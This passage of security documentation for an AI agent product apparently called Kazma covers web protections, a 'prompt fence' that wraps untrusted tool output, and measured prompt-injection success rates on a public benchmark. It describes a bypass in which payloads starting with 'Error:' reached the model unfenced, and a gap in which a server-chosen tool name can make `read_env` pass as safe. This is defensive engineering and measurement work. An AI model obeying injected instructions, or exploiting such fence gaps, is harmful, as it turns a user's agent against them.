| A credential phrase is masked by the value's shape | English and Arabic, on error text, an approval, the log and a weekly summary. A plain word after "is", with no separator, stays. See [What Kazma masks](../security/safety-design.md#what-kazma-masks) |
| CSRF | `csrf.py`: non-GET `/api/*` mismatched Origin/Referer host → 403. Use `request.url.hostname` (Starlette has no `.host`) |
| `/health/details` is sensitive | L-1; `/health/live` and `/health/ready` stay public |
| SSRF pin-IP | `validate_url` returns public IPs; `PinHostAsyncTransport` when no proxy; `assert_peer_public` after each hop |
| Errors | API `safe_error` / `validation_error`; no internals in 4xx/5xx bodies |
| Fenced tool output | Fetched pages / search / MCP resources go through `fence_untrusted` — see [section 10](#10-the-prompt-fence--what-it-stops-measured) |
| OAuth sign-ins (GitHub, Google, Microsoft) | Each is one attempt, started by a POST from Kazma's page, bound to that browser by a cookie, kept ten minutes and used once at the callback (`kazma_core/security/oauth_attempts.py`, `kazma_ui/oauth_sign_in.py`) |
| No popup sign-in | Every sign-in runs in the same tab and the provider sends the browser back; every page sends `Cross-Origin-Opener-Policy: same-origin`, so no page shares a window opener with another site (`tests/test_no_popup_sign_in.py`) |

CI: `tests/test_audit_2026_08_29_regressions.py`, `tests/test_audit_wave8.py`, `test_every_registered_tool_has_a_tier`.

---

## 10. The prompt fence — what it stops, measured

Untrusted text — fetched web pages, search snippets, MCP tool results and
resource bodies — is wrapped before a model sees it. The production entry point
is `fence_untrusted(content, *, source, is_error=False)` in
`kazma_core/safety/prompt_fence.py`; `format_untrusted_block` is the inner
function it calls.

**Trust comes from the caller, never from the content.** `is_error=True` is how
a caller says "this string is my own failure message, not third-party text", and
it is the only way to skip the fence. This is not a style preference: the flag
replaced a check that sniffed `content.startswith("Error:")`, and because every
caller forwards attacker-controlled text, an attacker who began a payload with
those six characters had it delivered to the model unfenced. A trust decision
read out of the content is a trust decision the attacker writes.

A fencing failure also fails **closed** — if the fence raises, the caller gets a
placeholder naming the source and the number of characters withheld, not the raw
text.

Document text is fenced by the documents platform itself, with
`format_untrusted_block` (sources `document`, `document_attachment` and
`document_knowledge`); see [Document security](../security/document-security).

### What it is measured to do

| | attack success | acted on the payload |
|---|---|---|
| undefended | 18.1% | 24.1% |
| spotlighting (4-character delimiter, from the literature) | 11.6% | 18.6% |
| **Kazma's fence** | **10.4%** | **14.8%** |

996 runs per condition on [AgentDojo](https://agentdojo.spylab.ai), a public
benchmark Kazma did not write, every condition measured four times. The fence
beats no-defense decisively (p < 0.001) and **cannot be told apart from a
four-character delimiter** (p = 0.39).

Both halves of that matter. Fencing untrusted tool output works. It is also not
where Kazma's advantage lies, and the page below says so rather than leaving you
to discover it.

### Before you rely on it

- [Prompt injection: the numbers](https://github.com/KazmaAI/kazma/blob/main/docs/INJECTION.md)
  — the full measurement, the payloads that still land, and the reproduction you
  can run for free with no API key.
- [Threat model](https://github.com/KazmaAI/kazma/blob/main/docs/THREAT_MODEL.md)
  — what each boundary stops and, stated plainly, what it does not. Approval is
  consent, not containment.
- [Known gaps](https://github.com/KazmaAI/kazma/blob/main/docs/KNOWN_GAPS.md)
  — open weaknesses, dated. Including one that affects **this** page's
  defaults: an MCP server's own tool name still classifies `read_env` as
  safe, and that label is not an approval. The call runs when you approve
  it, or when that name is on `KAZMA_MCP_SAFE_ALLOWLIST`. Production mode
  does not close it.

The fence reduces attack success. It does not eliminate it, and no honest number
here will ever be 0%.

---

## Documentation Audit Notes

- **Class name:** swarm safety is `SafetyMiddleware`, not `SafetyGate`/`SafetyChecker`.
- **Approve endpoint:** `routes_direct/misc.py` `approve_tool`, not `app.py`.
- **Do not pin line numbers.** `tool_worker_node` is `graph_tool_worker.py`; SSE SoT is the app.py recompile, not `get_streaming_graph()` (that path is checkpointer-less `auto_deny`).
- **FanOut, not Telegram-only.** Multiple platforms → `FanOutBusAdapter` tri-state.
- **`_EXTENDED_DANGER` is CANONICAL**, not a longer private list. MCP `classify_mcp_tool` remains pattern-based (unknown → danger).
- **"Trust tiers" do not exist** as a product feature — the hub's boolean `certified` flag, and an MCP server's `trust: trusted`, which skips the approval card for its tools (refused in production unless `KAZMA_MCP_TRUSTED_IN_PROD=1`).
- **MCP stdio has no auth.** Sandbox accordingly.
- Binding audit: [`AUDIT_DEEP_2026-09-01_EXEC.md`](https://github.com/KazmaAI/kazma/blob/main/docs/audits/AUDIT_DEEP_2026-09-01_EXEC.md).
